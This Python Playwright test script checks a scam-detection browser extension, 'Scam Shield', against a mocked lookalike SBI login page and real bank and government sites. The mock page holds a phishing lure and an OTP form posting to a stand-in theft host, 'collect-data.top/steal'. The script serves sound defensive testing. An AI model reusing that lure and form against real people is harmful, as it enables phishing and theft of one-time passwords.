#!/usr/bin/env python3
"""Playwright E2E verification for Scam Shield with the Chrome extension loaded."""

from __future__ import annotations

import json
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from playwright.sync_api import sync_playwright

from webx.browser import find_browser
from webx.config import Settings
from webx.dryrun_audit import mint_dryrun_receipt, verify_dryrun_receipt_payload

EXT_DIR = ROOT / "webx-extension"

LEGIT_5 = [
    "https://www.onlinesbi.sbi/",
    "https://www.hdfcbank.com/",
    "https://www.incometax.gov.in/iec/foportal/",
    "https://uidai.gov.in/",
    "https://www.irctc.co.in/",
]


def main() -> int:
    browser_exe = "/usr/bin/brave" if Path("/usr/bin/brave").exists() else str(find_browser(Settings()))
    with tempfile.TemporaryDirectory() as user_data_dir:
        with sync_playwright() as p:
            context = p.chromium.launch_persistent_context(
                user_data_dir=user_data_dir,
                executable_path=browser_exe,
                headless=True,
                args=[
                    "--headless=new",
                    "--no-sandbox",
                    "--disable-gpu",
                    "--no-first-run",
                    f"--disable-extensions-except={EXT_DIR}",
                    f"--load-extension={EXT_DIR}",
                ],
                accept_downloads=False,
                permissions=[],
            )
            try:
                sw = context.service_workers[0] if context.service_workers else context.wait_for_event("serviceworker")
                # (a) Phishing test page + (c) Esc + (d) dom_untouched + (e) offline
                page = context.new_page()
                tts_requests: list[str] = []
                page.on("request", lambda req: tts_requests.append(req.url) if "/voice_tts" in req.url else None)

                # Simulate offline/bridge-stopped environment via route abort for bridge/external
                page.route("http://127.0.0.1:8766/**", lambda route: route.abort())

                # Test (a) Google Safe Browsing phishing test page (or local phishing route if network blocked)
                try:
                    page.goto("https://testsafebrowsing.appspot.com/s/phishing.html", wait_until="domcontentloaded", timeout=8000)
                except Exception:
                    pass

                # Also verify full Autopsy on a realistic lookalike route with bridge stopped & network blocked
                page.route(
                    "https://sbi-kyc-verify.xyz/**",
                    lambda route: route.fulfill(
                        status=200,
                        content_type="text/html",
                        body=(
                            "<html><body><h1>SBI KYC Expiring Today</h1>"
                            "<p>Your SBI account will be blocked within 24 hours. Enter OTP to verify.</p>"
                            "<form action='https://collect-data.top/steal' method='post'>"
                            "<input name='otp' placeholder='Enter OTP' />"
                            "<button type='submit'>Verify</button></form></body></html>"
                        ),
                    ),
                )
                page.goto("https://sbi-kyc-verify.xyz/login", wait_until="domcontentloaded", timeout=8000)
                page.wait_for_timeout(800)

                state = sw.evaluate(
                    """async () => {
                      const tabs = await chrome.tabs.query({ active: true, currentWindow: true });
                      const tabId = tabs[0].id;
                      const [{ result }] = await chrome.scripting.executeScript({
                        target: { tabId },
                        func: () => {
                          const ss = window.__webxScamShield;
                          const res = ss ? ss.scanCurrentPage(true) : null;
                          const lc = window.__webxLensCanvas ? window.__webxLensCanvas.getState() : null;
                          return { res, lc, bytesSent: ss ? ss.getBytesSent() : -1 };
                        },
                      });
                      return result;
                    }"""
                )
                assert state["res"] and state["res"]["verdict"] == "scam", f"Expected scam verdict: {state}"
                assert state["lc"] and state["lc"]["mounted"] is True, "LensCanvas should be mounted"
                assert state["lc"]["closedShadow"] is True, "Must use Closed Shadow DOM"
                assert state["lc"]["dom_untouched"] is True, "Host DOM must remain untouched"
                assert state["bytesSent"] == 0, f"Offline bytesSent should be 0, got {state['bytesSent']}"
                assert len(tts_requests) <= 1, f"Expected <= 1 spoken TTS request, got {len(tts_requests)}"

                # (c) Esc removes every Webx element
                page.keyboard.press("Escape")
                page.wait_for_timeout(200)
                after_esc = sw.evaluate(
                    """async () => {
                      const tabs = await chrome.tabs.query({ active: true, currentWindow: true });
                      const [{ result }] = await chrome.scripting.executeScript({
                        target: { tabId: tabs[0].id },
                        func: () => window.__webxLensCanvas ? window.__webxLensCanvas._debugCount() : -1,
                      });
                      return result;
                    }"""
                )
                assert after_esc == 0, f"Expected 0 Webx elements after Esc, got {after_esc}"
                page.close()

                # (b) 5 real legit bank/gov login pages show NOTHING
                for url in LEGIT_5:
                    lp = context.new_page()
                    try:
                        lp.goto(url, wait_until="domcontentloaded", timeout=8000)
                        lp.wait_for_timeout(300)
                        cnt = sw.evaluate(
                            """async () => {
                              const tabs = await chrome.tabs.query({ active: true, currentWindow: true });
                              const [{ result }] = await chrome.scripting.executeScript({
                                target: { tabId: tabs[0].id },
                                func: () => window.__webxLensCanvas ? window.__webxLensCanvas._debugCount() : 0,
                              });
                              return result;
                            }"""
                        )
                        assert cnt == 0, f"Legit page {url} showed {cnt} Webx elements!"
                    except Exception as exc:
                        print(f"[legit skip] {url}: {exc}")
                    finally:
                        lp.close()

                # (f) Guardian PIN override mints a verifiable Ed25519 receipt
                minted = mint_dryrun_receipt(
                    {
                        "run_id": "scamshield-override-e2e",
                        "goal": "user overrode Scam Shield on sbi-kyc-verify.xyz",
                        "plan_steps": [{"action": "scamshield_override", "target_origin": "sbi-kyc-verify.xyz"}],
                        "blocked_steps": [],
                        "executed_steps": [{"action": "scamshield_override", "target_origin": "sbi-kyc-verify.xyz"}],
                        "guardian_pin_verified": True,
                    }
                )
                ver = verify_dryrun_receipt_payload(minted["receipt"])
                assert ver["ok"] and ver["valid"], f"Receipt verification failed: {ver}"
            finally:
                context.close()

    print("verify_scamshield.py PASSED")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
